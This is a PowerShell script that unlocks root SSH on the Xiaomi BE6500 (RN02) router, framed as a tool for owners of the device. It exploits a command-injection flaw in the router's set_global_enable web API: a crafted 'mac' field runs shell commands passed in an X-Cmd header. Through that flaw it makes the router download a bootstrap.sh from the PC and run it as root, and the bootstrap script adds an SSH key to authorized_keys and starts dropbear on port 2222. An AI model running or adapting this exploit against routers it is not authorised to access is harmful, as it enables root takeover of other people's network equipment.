#Requires -Version 5.1
<#
.SYNOPSIS
  Xiaomi BE6500 (RN02) SSH Unlock Helper (v7)

.DESCRIPTION
  Opens a temporary public-key-only Dropbear on LAN 2222 via the
  set_global_enable / X-Cmd flaw, then drops you into an interactive
  SSH shell on the router. Safe to re-run (idempotent).

  Pass -Diagnostics to collect router diagnostics and exit without an
  interactive session.

  Original technique:
    Soraray/BE6500-SSH-Tutorial
    https://github.com/Soraray/BE6500-SSH-Tutorial
    (Guide compiled 2026-11-19 · Real-device verified 2026-10-08 / 2026-10-09)

  Security note:
    Defaults to UserKnownHostsFile=NUL + StrictHostKeyChecking=no,
    intended for short-lived wired-LAN access on Windows Win32 OpenSSH.

  Logging note:
    Start-Transcript records raw keyboard input including the stok.
    rn02-run-*.log is masked on exit (stok replaced with ***), but review
    the file before sharing it publicly.

.PARAMETER RouterIP
  Router LAN IP (default: 192.168.31.1)

.PARAMETER PcIP
  PC LAN IP. Auto-detected if omitted.

.PARAMETER KeyPath
  RSA private key path. Created if missing.
  (default: "$env:USERPROFILE\rn02_key")

.PARAMETER HttpPort
  HTTP server port for bootstrap delivery. (default: 47802)

.PARAMETER StrictHostKey
  Use a real known_hosts file with StrictHostKeyChecking=accept-new.

.PARAMETER Force
  Skip the terms prompt and the "kill existing server?" prompt.

.PARAMETER Diagnostics
  Non-interactive: collect diagnostics only, save to rn02-diag.txt, exit.

.EXAMPLE
  .\rn02-ssh-unlock.ps1
  Open an interactive SSH shell on the router.

.EXAMPLE
  .\rn02-ssh-unlock.ps1 -StrictHostKey
  Interactive SSH with host-key verification.

.EXAMPLE
  .\rn02-ssh-unlock.ps1 -Diagnostics
  Collect router diagnostics and exit.
#>

# ==== MIT License ====
# Copyright (c) 2026 junkim0215 (Jun-Hyuk Kim)
#
# Original technique:
#   https://github.com/Soraray/BE6500-SSH-Tutorial
#
# Permission is hereby granted, free of charge, to any person obtaining a copy
# of this software and associated documentation files (the "Software"), to deal
# in the Software without restriction, including without limitation the rights
# to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
# copies of the Software, and to permit persons to whom the Software is
# furnished to do so, subject to the following conditions:
# The above copyright notice and this permission notice shall be included in
# all copies or substantial portions of the Software.
# THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND.
# ======================

[CmdletBinding()]
param(
    [string]$RouterIP = '192.168.31.1',
    [string]$PcIP,
    [string]$KeyPath  = "$env:USERPROFILE\rn02_key",
    [int]$HttpPort    = 47802,
    [switch]$StrictHostKey,
    [switch]$Force,
    [switch]$Diagnostics
)

$ErrorActionPreference = 'Stop'
$script:TranscriptStarted = $false
$script:HttpJob = $null
$script:HttpLog = $null
$script:KilledExistingPy = @()

# ---------------- helpers ----------------
function Stage($m) { Write-Host "`n=== $m ===" -ForegroundColor Cyan }
function OK($m)    { Write-Host "  [OK] $m" -ForegroundColor Green }
function WARN($m)  { Write-Host "  [WARN] $m" -ForegroundColor Yellow }
function ERR($m)   { Write-Host "  [ERR] $m" -ForegroundColor Red }
function Mask-Uri($u) { if (-not $u) { return '' }; return ($u -replace '(stok=)[^/&]+', '$1***') }
function Test-TcpPort {
    param([string]$Target, [int]$Port, [int]$TimeoutMs = 3000)
    try {
        $tc = New-Object Net.Sockets.TcpClient
        $ar = $tc.BeginConnect($Target, $Port, $null, $null)
        if ($ar.AsyncWaitHandle.WaitOne($TimeoutMs)) { $tc.EndConnect($ar); $tc.Close(); return $true }
        $tc.Close()
    } catch {}
    return $false
}
function Get-LanIP {
    param([string]$Target, [int]$Port = 80)
    try {
        $s = New-Object Net.Sockets.Socket 'InterNetwork','Dgram','Udp'
        $s.Connect($Target, $Port)
        $ip = ([Net.IPEndPoint]$s.LocalEndPoint).Address.ToString()
        $s.Close()
        if ($ip -and $ip -notmatch '^(127\.|0\.0\.0\.0)') { return $ip }
    } catch {}
    $cands = Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue |
        Where-Object { $_.IPAddress -match '^(10\.|172\.(1[6-9]|2[0-9]|3[01])\.|192\.168\.)' -and $_.IPAddress -ne $Target }
    if ($cands) { return ($cands | Select-Object -First 1).IPAddress }
    return $null
}
function Find-Python {
    foreach ($name in 'python','py','python3') {
        $c = Get-Command $name -ErrorAction SilentlyContinue
        if ($c) { try { $v = & $c.Source --version 2>&1; if ($v -match 'Python 3') { return $c.Source } } catch {} }
    }
    return $null
}
function Stop-HttpJob {
    if ($script:HttpJob) {
        Stop-Job $script:HttpJob -ErrorAction SilentlyContinue
        Remove-Job $script:HttpJob -Force -ErrorAction SilentlyContinue
        $script:HttpJob = $null
    }
}
function Mask-Transcript {
    param([string]$Path)
    if (-not (Test-Path $Path)) { return }
    try {
        $c = Get-Content -LiteralPath $Path -Raw -ErrorAction Stop
        $m = $c `
            -replace '(stok=)[a-f0-9]{16,}', '$1***' `
            -replace '(stok:\s*)[a-f0-9]{16,}', '$1***'
        if ($m -ne $c) {
            [IO.File]::WriteAllText($Path, $m, (New-Object Text.UTF8Encoding $false))
        }
    } catch {}
}

# ---------------- 0. Terms of Use ----------------
Stage '0. 사용 조건 / Terms of Use'
Write-Host '  본 스크립트는 Web API 결함을 이용해 라우터에 임시 SSH를 엽니다.'
Write-Host '  This script opens temporary SSH on the router via a Web API flaw.'
Write-Host ''
Write-Host '  - 본인 소유 기기에만 사용하세요. / Use only on devices you own.'
Write-Host '  - OpenWrt 설치 등 flash 쓰기 전에 반드시 백업/복구 경로를 확보하세요.'
Write-Host '    Secure backup/recovery before any flash operation.'
Write-Host '  - Xiaomi가 펌웨어로 패치하면 동작하지 않을 수 있습니다.'
Write-Host '    Xiaomi may patch this in a future firmware.'
Write-Host '  - 기본값은 host key 검증을 생략합니다 (LAN 직결 임시 용도 전제).'
Write-Host '    Defaults skip host-key verification (wired-LAN temporary use).'
if (-not $Force) {
    $ack = Read-Host '  동의하면 "yes" 입력 / Type "yes" to agree'
    if ($ack -ne 'yes') { ERR '취소 / cancelled'; exit 1 }
}

# ---------------- 1. Transcript ----------------
$logDir = Split-Path -Parent $KeyPath
if (-not $logDir) { $logDir = (Get-Location).Path }
if (-not (Test-Path $logDir)) { New-Item -ItemType Directory -Path $logDir -Force | Out-Null }
$transcript = Join-Path $logDir ("rn02-run-{0}.log" -f (Get-Date -Format 'yyyyMMdd-HHmmss'))
try { Start-Transcript -Path $transcript -Force | Out-Null; $script:TranscriptStarted = $true } catch {}

try {

    # ---------------- 2. Environment check ----------------
    Stage '1. 환경 확인 / Environment check'
    $pyExe = Find-Python
    if (-not $pyExe) { ERR 'Python 3 없음 / Python 3 not found'; exit 1 }
    OK "python=$pyExe"

    if (-not (Get-Command ssh -ErrorAction SilentlyContinue)) {
        ERR 'OpenSSH 클라이언트 없음 / OpenSSH client missing'; exit 1
    }
    OK "ssh=$((Get-Command ssh).Source)"

    if (-not $PcIP) { $PcIP = Get-LanIP $RouterIP }
    if (-not $PcIP) { ERR 'PC LAN IP 자동 감지 실패 / auto-detect failed. Use -PcIP'; exit 1 }
    OK "PC=$PcIP  Router=$RouterIP"

    if (-not (Test-TcpPort -Target $RouterIP -Port 80 -TimeoutMs 3000)) {
        ERR "$RouterIP`:80 도달 불가 / unreachable"; exit 1
    }
    OK 'Router:80 도달 가능 / reachable'

    # ---------------- 3. RSA key ----------------
    Stage '2. RSA 키 / RSA key'
    if (-not (Test-Path $KeyPath)) {
        Write-Host "  생성 / generating: $KeyPath"
        $escKey = $KeyPath.Replace('"', '""')
        & cmd /c ('ssh-keygen -t rsa -b 3072 -f "' + $escKey + '" -N "" -q')
        if (-not (Test-Path $KeyPath) -or -not (Test-Path "$KeyPath.pub")) {
            ERR 'ssh-keygen 실패 / failed'; exit 1
        }
    } else { Write-Host "  기존 키 사용 / reusing key: $KeyPath" }
    OK "pub=$KeyPath.pub"

    # ---------------- 4. Build SSH options ----------------
    if ($StrictHostKey) {
        $kh = "$env:USERPROFILE\rn02_known_hosts"
        $strictOpts = @('-o',"UserKnownHostsFile=$kh",'-o','StrictHostKeyChecking=accept-new')
    } else {
        $kh = $null
        $strictOpts = @('-o','UserKnownHostsFile=NUL','-o','StrictHostKeyChecking=no')
    }
    $sshOpt = @('-i',$KeyPath,'-p','2222') + $strictOpts + @(
        '-o','PubkeyAcceptedAlgorithms=+ssh-rsa',
        '-o','HostkeyAlgorithms=+ssh-rsa',
        '-o','LogLevel=ERROR',
        '-o','IdentitiesOnly=yes',
        '-o','ConnectTimeout=10')

    # ---------------- 5. Pre-check existing SSH ----------------
    Stage '3. 기존 SSH 선검사 / Pre-check existing SSH'
    $probeOpt = @('-i',$KeyPath,'-p','2222') + $strictOpts + @(
        '-o','PubkeyAcceptedAlgorithms=+ssh-rsa',
        '-o','HostkeyAlgorithms=+ssh-rsa',
        '-o','LogLevel=ERROR','-o','IdentitiesOnly=yes',
        '-o','ConnectTimeout=5','-o','BatchMode=yes')

    $sshAlreadyWorks = $false
    if (Test-TcpPort -Target $RouterIP -Port 2222 -TimeoutMs 1000) {
        $oldEAP = $ErrorActionPreference
        $ErrorActionPreference = 'Continue'
        try { $probe = & ssh @probeOpt root@$RouterIP 'echo RN02_PROBE_OK' 2>&1 }
        finally { $ErrorActionPreference = $oldEAP }
        if ((($probe | ForEach-Object { "$_" }) -join "`n") -match 'RN02_PROBE_OK') {
            OK '기존 SSH 세션 재사용 / reusing existing SSH session'
            $sshAlreadyWorks = $true
        } else {
            WARN '2222 열려있으나 키 인증 실패 / port open but key auth failed'
        }
    } else {
        Write-Host '  2222 닫힘 → bootstrap 필요 / port closed, bootstrap required'
    }

    $ownServer = $false
    $httpLog = Join-Path $env:TEMP "rn02-http-$HttpPort.log"
    $script:HttpLog = $httpLog

    if (-not $sshAlreadyWorks) {

        # ---------------- 6. Dist dir ----------------
        Stage '4. bootstrap.sh / k.pub 준비 / preparing'
        $pubDir = Join-Path $logDir 'rn02-public'
        New-Item -ItemType Directory -Path $pubDir -Force | Out-Null

        $kpubBytes = [IO.File]::ReadAllBytes("$KeyPath.pub")
        if ($kpubBytes.Length -gt 3 -and $kpubBytes[0] -eq 0xEF -and $kpubBytes[1] -eq 0xBB -and $kpubBytes[2] -eq 0xBF) {
            $kpubBytes = $kpubBytes[3..($kpubBytes.Length-1)]
        }
        $kpubText = [Text.Encoding]::UTF8.GetString($kpubBytes)
        if (-not $kpubText.EndsWith("`n")) { $kpubText += "`n" }
        [IO.File]::WriteAllText((Join-Path $pubDir 'k.pub'), $kpubText, (New-Object Text.UTF8Encoding $false))
        OK 'k.pub'

        # Idempotent bootstrap: append our key (backup), skip if 2222 already listening.
        $bootstrap = @"
#!/bin/sh
set -eu

AUTH=/etc/dropbear/authorized_keys
mkdir -p /etc/dropbear
chmod 700 /etc/dropbear

fetch() {
    if [ -x /bin/uclient-fetch ]; then /bin/uclient-fetch "`$1" -O "`$2"
    elif command -v wget >/dev/null 2>&1; then wget -q -O "`$2" "`$1"
    elif command -v curl >/dev/null 2>&1; then curl -fsSL -o "`$2" "`$1"
    else return 1; fi
}

fetch "http://${PcIP}:${HttpPort}/k.pub" /tmp/rn02-k.pub || { echo 'STOP: fetch failed'; exit 1; }
test -s /tmp/rn02-k.pub || { echo 'STOP: k.pub empty'; exit 1; }
grep -q '^ssh-rsa ' /tmp/rn02-k.pub || { echo 'STOP: no ssh-rsa line'; exit 1; }

OUR_KEY=`$(cat /tmp/rn02-k.pub)

if [ -s "`$AUTH" ] && grep -qF "`$OUR_KEY" "`$AUTH" 2>/dev/null; then
    echo 'OK: our key already installed'
else
    if [ -s "`$AUTH" ]; then
        BAK="/tmp/rn02-ak.bak.`$\$"
        cp "`$AUTH" "`$BAK"
        echo "BACKUP: `$BAK"
    fi
    cat /tmp/rn02-k.pub >> "`$AUTH"
    chmod 600 "`$AUTH"
    echo 'INFO: our key appended to authorized_keys'
fi

if netstat -lnt 2>/dev/null | grep -q ':2222 '; then
    echo 'OK: port 2222 already listening'
else
    if pidof dropbear >/dev/null 2>&1; then
        echo 'INFO: dropbear running but 2222 not listening, restarting'
        killall dropbear 2>/dev/null || true
        sleep 1
    fi
    if [ -e /etc/dropbear/dropbear_rsa_host_key ] && [ ! -s /etc/dropbear/dropbear_rsa_host_key ]; then
        rm /etc/dropbear/dropbear_rsa_host_key
    fi
    /usr/sbin/dropbear -R -p ${RouterIP}:2222 -s
    echo 'STARTED: dropbear on 2222'
fi

echo 'DONE'
"@ -replace "`r`n", "`n"
        [IO.File]::WriteAllText((Join-Path $pubDir 'bootstrap.sh'), $bootstrap, (New-Object Text.UTF8Encoding $false))
        OK 'bootstrap.sh (idempotent, LF)'

        # ---------------- 7. HTTP server ----------------
        Stage '5. HTTP 서버 / HTTP server'
        $httpStarted = $false
        try {
            $existing = Invoke-WebRequest -UseBasicParsing "http://$PcIP`:$HttpPort/k.pub" -TimeoutSec 2
            $existingText = if ($existing.Content -is [byte[]]) { [Text.Encoding]::UTF8.GetString($existing.Content) } else { [string]$existing.Content }
            $expected = (Get-Content (Join-Path $pubDir 'k.pub') -Raw).Trim()
            if ($existing.StatusCode -eq 200 -and $existingText.Trim() -eq $expected) {
                OK "기존 HTTP 서버 재사용 / reusing (http://$PcIP`:$HttpPort/)"; $httpStarted = $true
            }
        } catch {}

        if (-not $httpStarted) {
            $existingPy = Get-CimInstance Win32_Process -ErrorAction SilentlyContinue |
                Where-Object { $_.CommandLine -and $_.CommandLine -match "http\.server\s+$HttpPort(\s|$)" }
            if ($existingPy) {
                $script:KilledExistingPy = @($existingPy | ForEach-Object { [pscustomobject]@{ ProcessId=$_.ProcessId; CommandLine=$_.CommandLine } })
                WARN "포트 $HttpPort 에 python http.server 실행 중 / already running (PID: $($existingPy.ProcessId -join ','))"
                if (-not $Force) {
                    $ans = Read-Host '  종료하고 계속? / kill and continue? (y/N)'
                    if ($ans -ne 'y') { ERR '취소 / cancelled'; exit 1 }
                }
                $existingPy | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
                Start-Sleep 1
            }
            Remove-Item $httpLog -Force -ErrorAction SilentlyContinue
            $script:HttpJob = Start-Job -ScriptBlock {
                param($exe, $port, $bind, $dir, $logPath)
                Set-Location $dir
                & $exe -u -m http.server $port --bind $bind 2> $logPath
            } -ArgumentList $pyExe, $HttpPort, $PcIP, $pubDir, $httpLog

            $ready = $false
            for ($i = 0; $i -lt 16; $i++) {
                Start-Sleep -Milliseconds 500
                try { Invoke-WebRequest -UseBasicParsing "http://$PcIP`:$HttpPort/k.pub" -TimeoutSec 2 | Out-Null; $ready = $true; break } catch {}
            }
            if (-not $ready) { ERR 'HTTP 서버 시작 실패 / start failed'; exit 1 }
            OK "http://$PcIP`:$HttpPort/ (Job $($script:HttpJob.Id))"
            $ownServer = $true
        }

        # ---------------- 8. stok ----------------
        Stage '6. stok 입력 / Enter stok'
        Write-Host "  1) 브라우저에서 로그인 / log in at http://$RouterIP"
        Write-Host "  2) 주소창 ';stok=' 뒤 ~ 다음 '/' 앞 문자열 복사"
        Write-Host "     copy the string after ';stok=' up to the next '/' in the URL bar"
        Write-Host '  [참고/Note] 실행 로그에 stok이 기록되며, 종료 시 ***로 마스킹됩니다.' -ForegroundColor DarkYellow
        Write-Host '              The stok will be recorded in the run log and masked on exit.' -ForegroundColor DarkYellow
        $stok = (Read-Host '  stok').Trim()
        if (-not $stok) { ERR 'stok 비어있음 / empty stok'; exit 1 }
        $unlockUri = "http://$RouterIP/cgi-bin/luci/;stok=$stok/api/device_security/local_access/set_global_enable"
        OK (Mask-Uri $unlockUri)

        function Send-Cmd([string]$c) {
            $sw = [Diagnostics.Stopwatch]::StartNew()
            try {
                $r = Invoke-WebRequest -UseBasicParsing -Method Post -Uri $unlockUri `
                    -ContentType 'application/x-www-form-urlencoded' `
                    -Headers @{ 'X-Cmd' = $c } `
                    -Body 'mac=%27%3B%20%24HTTP_X_CMD%20%23&enable=0' -TimeoutSec 60
                $sw.Stop()
                [pscustomobject]@{ Code=$r.StatusCode; Elapsed=$sw.Elapsed.TotalSeconds; Error=$null }
            } catch {
                $sw.Stop()
                [pscustomobject]@{ Code=$null; Elapsed=$sw.Elapsed.TotalSeconds; Error=(Mask-Uri $_.Exception.Message) }
            }
        }

        # ---------------- 9. sleep 20 verification ----------------
        Stage '7. 명령 실행 검증 / command-exec verification (sleep 20)'
        $r = Send-Cmd 'sleep 20'
        Write-Host ("  code={0} elapsed={1:N1}s" -f $r.Code, $r.Elapsed)
        if ($r.Error) { ERR $r.Error; exit 1 }
        if ($r.Elapsed -lt 15) {
            ERR '명령이 실행되지 않음 (응답 너무 빠름) / command did NOT execute (too fast)'
            Write-Host '  -> 브라우저 로그아웃/재로그인, 새 stok 재시도'
            exit 1
        }
        OK "명령 실행 확인 / command executed ($([int]$r.Elapsed)s)"

        # ---------------- 10. bootstrap: rm -> fetch -> exec ----------------
        Stage '8. bootstrap 실행 / bootstrap execution'

        Write-Host '  rm /tmp/b.sh ...'
        $r = Send-Cmd 'rm -f /tmp/b.sh'
        Write-Host ("    code={0} elapsed={1:N1}s" -f $r.Code, $r.Elapsed)

        Write-Host '  fetch bootstrap.sh ...'
        $r = Send-Cmd "/bin/uclient-fetch http://${PcIP}:${HttpPort}/bootstrap.sh -O /tmp/b.sh"
        Write-Host ("    code={0} elapsed={1:N1}s" -f $r.Code, $r.Elapsed)

        Write-Host '  exec bootstrap.sh ...'
        $r = Send-Cmd '/bin/sh /tmp/b.sh'
        Write-Host ("    code={0} elapsed={1:N1}s" -f $r.Code, $r.Elapsed)

        if ($ownServer -and $script:HttpJob) {
            $routerEsc = [regex]::Escape($RouterIP)
            $routerKpubPattern = "$routerEsc[^\r\n]*GET /k\.pub"
            $httpLogContent = ''
            $deadline = (Get-Date).AddSeconds(10)
            do {
                Start-Sleep -Milliseconds 500
                if (Test-Path $httpLog) { $httpLogContent = Get-Content $httpLog -Raw -ErrorAction SilentlyContinue }
                if (-not $httpLogContent) { $httpLogContent = '' }
                if ($httpLogContent -match 'GET /bootstrap\.sh' -and $httpLogContent -match $routerKpubPattern) { break }
            } while ((Get-Date) -lt $deadline)

            if ($httpLogContent -notmatch 'GET /bootstrap\.sh') {
                WARN 'bootstrap.sh GET 확인 안 됨 / bootstrap.sh GET not seen'
                Write-Host '  → 2222 폴링으로 계속 / continuing with 2222 poll'
            } elseif ($httpLogContent -notmatch $routerKpubPattern) {
                WARN '/k.pub GET 없음 / no /k.pub GET (may have exited early)'
                Write-Host '  → 2222 폴링으로 계속 / continuing with 2222 poll'
            } else {
                OK 'HTTP 로그 정상 / HTTP log OK'
            }
        }
    }

    # ---------------- 11. poll 2222 ----------------
    Stage '9. 2222 포트 대기 / waiting for port 2222'
    $ok2222 = $false
    for ($i = 0; $i -lt 40; $i++) {
        if (Test-TcpPort -Target $RouterIP -Port 2222 -TimeoutMs 500) { $ok2222 = $true; break }
        Start-Sleep -Milliseconds 300
    }
    if (-not $ok2222) { ERR '2222 포트 열리지 않음 / port 2222 did not open'; exit 1 }
    OK '2222 열림 / open'

    # ---------------- 12. Stop HTTP before SSH session ----------------
    if ($ownServer) { Stop-HttpJob; OK 'HTTP 서버 종료 / HTTP server stopped' }

    # ---------------- 13. SSH: interactive (default) or diagnostics ----------------
    if ($Diagnostics) {
        Stage '10. SSH 진단 모드 / SSH diagnostics mode'
        $remoteCmd = @'
echo === id ===
id
echo === uname ===
uname -a
echo === model ===
cat /proc/xiaoqiang/model 2>/dev/null || nvram get model 2>/dev/null || echo missing
echo === mtd ===
cat /proc/mtd
echo === cmdline ===
cat /proc/cmdline
echo === mtdnames ===
for f in /sys/class/mtd/mtd*/name
do
  printf '%s: ' "$f"
  cat "$f" 2>/dev/null || echo missing
done
echo === df ===
df -h
echo === openwrt ===
cat /etc/openwrt_release 2>/dev/null || echo none
echo === DONE ===
'@ -replace "`r`n","`n"

        $diagFile = Join-Path $logDir 'rn02-diag.txt'
        $oldEAP = $ErrorActionPreference
        $ErrorActionPreference = 'Continue'
        try { $diagOut = & ssh @sshOpt root@$RouterIP $remoteCmd 2>&1 }
        finally { $ErrorActionPreference = $oldEAP }
        $sshExit = $LASTEXITCODE
        $diagOut = @($diagOut | ForEach-Object { "$_" })
        $diagText = $diagOut -join "`n"

        $sshOk = $true
        if ($sshExit -ne 0) { ERR "ssh 종료코드 / exit code $sshExit"; $sshOk = $false }
        if ($diagText -notmatch '(?m)^=== DONE ===\r?$') {
            ERR '진단 마커 없음 / DONE marker missing'; $sshOk = $false
        }
        if (-not $sshOk) {
            Write-Host '  최근 출력 / last lines:'
            $diagOut | Select-Object -Last 20 | ForEach-Object { Write-Host "    $_" }
            exit 1
        }

        [IO.File]::WriteAllLines($diagFile, $diagOut, (New-Object Text.UTF8Encoding $false))
        OK "진단 저장 / diagnostics saved: $diagFile"
        Write-Host ''
        Write-Host '-------- 진단 결과 요약 / diagnostics (first 40 lines) --------' -ForegroundColor Cyan
        $diagOut | Select-Object -First 40 | ForEach-Object { Write-Host $_ }
        Write-Host '-------------------------------------------------------------' -ForegroundColor Cyan
        Write-Host "`n  진단 파일 / diag file: $diagFile" -ForegroundColor Yellow
    } else {
        Stage '10. SSH 세션 시작 / Starting interactive SSH session'
        Write-Host '  라우터 셸로 진입합니다. 종료하려면 exit 입력.'
        Write-Host '  Entering router shell. Type exit to return.' -ForegroundColor Yellow
        Write-Host ''

        $oldEAP = $ErrorActionPreference
        $ErrorActionPreference = 'Continue'
        try { & ssh @sshOpt root@$RouterIP }
        finally { $ErrorActionPreference = $oldEAP }
        $sshExit = $LASTEXITCODE

        Write-Host ''
        if ($sshExit -eq 0) { OK 'SSH 세션 종료 / SSH session ended' }
        else { WARN "SSH 세션 비정상 종료 / SSH exited with code $sshExit" }
    }

    # ---------------- 14. Final message ----------------
    Write-Host "`n=== 완료 / Done ===" -ForegroundColor Green
    Write-Host '  다음에 SSH 접속 / next time, connect with:' -ForegroundColor Yellow
    if ($StrictHostKey) {
        Write-Host "  ssh -i `"$KeyPath`" -p 2222 -o UserKnownHostsFile=`"$kh`" -o StrictHostKeyChecking=accept-new -o PubkeyAcceptedAlgorithms=+ssh-rsa -o HostkeyAlgorithms=+ssh-rsa root@$RouterIP"
    } else {
        Write-Host "  ssh -i `"$KeyPath`" -p 2222 -o UserKnownHostsFile=NUL -o StrictHostKeyChecking=no -o PubkeyAcceptedAlgorithms=+ssh-rsa -o HostkeyAlgorithms=+ssh-rsa root@$RouterIP"
    }
    Write-Host "`n  실행 로그 / run log: $transcript" -ForegroundColor Yellow
    Write-Host '  [주의/Note] 포트 2222는 재부팅 후 닫힙니다. 스크립트를 다시 실행하세요.' -ForegroundColor DarkYellow
    Write-Host '              Port 2222 closes after reboot. Re-run this script to reopen.'

    if (-not $Diagnostics -and -not $StrictHostKey) {
        Write-Host '  [주의/Note] 위 SSH 명령은 host key 검증을 생략합니다 (LAN 직결 임시 용도).' -ForegroundColor DarkYellow
        Write-Host '              The SSH command above skips host-key verification (wired-LAN temporary use).'
    }

    if ($script:KilledExistingPy.Count -gt 0) {
        Write-Host ''
        WARN '이 스크립트가 종료한 기존 python http.server / killed by this script:'
        foreach ($p in $script:KilledExistingPy) {
            Write-Host "  PID $($p.ProcessId): $($p.CommandLine)" -ForegroundColor DarkYellow
        }
    }

} finally {
    Stop-HttpJob
    if ($script:TranscriptStarted) { try { Stop-Transcript | Out-Null } catch {} }
    Mask-Transcript -Path $transcript
}